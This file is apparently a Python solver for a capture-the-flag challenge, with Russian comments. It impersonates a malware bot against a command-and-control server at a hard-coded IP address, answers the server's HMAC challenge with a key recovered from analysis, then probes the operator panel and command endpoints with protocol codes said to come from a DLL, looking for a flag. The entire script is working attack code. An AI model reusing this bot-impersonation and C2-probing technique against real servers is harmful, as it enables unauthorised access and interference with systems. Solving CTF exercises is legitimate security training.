#!/usr/bin/env python3
"""Полная цепочка: мёртвый ящик -> C2 -> register -> auth (HMAC) -> операторская панель -> флаг."""
import hashlib, hmac, json, re, subprocess, sys, time
from Cryptodome.Cipher import AES

C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
KEY = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')


def req(method, path, obj=None):
    cmd = ['curl', '-sS', '-m', '20', '-A', UA, '-X', method, C + path,
           '-H', 'Accept: application/json,*/*']
    if obj is not None:
        cmd += ['-H', 'Content-Type: application/json', '-d', json.dumps(obj)]
    return subprocess.run(cmd, capture_output=True, text=True).stdout


reg = json.loads(req('POST', '/api/register', {'bot_id': 'tb01'}))
ch = reg['challenge']
print('challenge:', ch)
resp = hmac.new(KEY, bytes.fromhex(ch), hashlib.sha256).hexdigest()
auth = json.loads(req('POST', '/api/auth', {'bot_id': 'tb01', 'challenge': ch, 'response': resp}))
print('auth:', json.dumps(auth, ensure_ascii=False)[:300])
panel = auth.get('operator_panel')
token = auth.get('session_token')

for path in [panel, '/api/command', '/api/data', '/api/result']:
    if not path:
        continue
    out = req('GET', path)
    print(f'\n════ GET {path} ════')
    print(out[:1500])
    for m in FLAG.finditer(out):
        print('\n!!! ФЛАГ:', m.group(0))
    time.sleep(0.4)

# POST-варианты командного протокола из DLL
for obj in [{'cmd': '0x42'}, {'cmd': '0x99'}, {'status': 'ready'}, {'bot_id': 'tb01'}]:
    out = req('POST', '/api/command', obj)
    print(f'\n════ POST /api/command {obj} ════')
    print(out[:800])
    for m in FLAG.finditer(out):
        print('\n!!! ФЛАГ:', m.group(0))
    time.sleep(0.4)
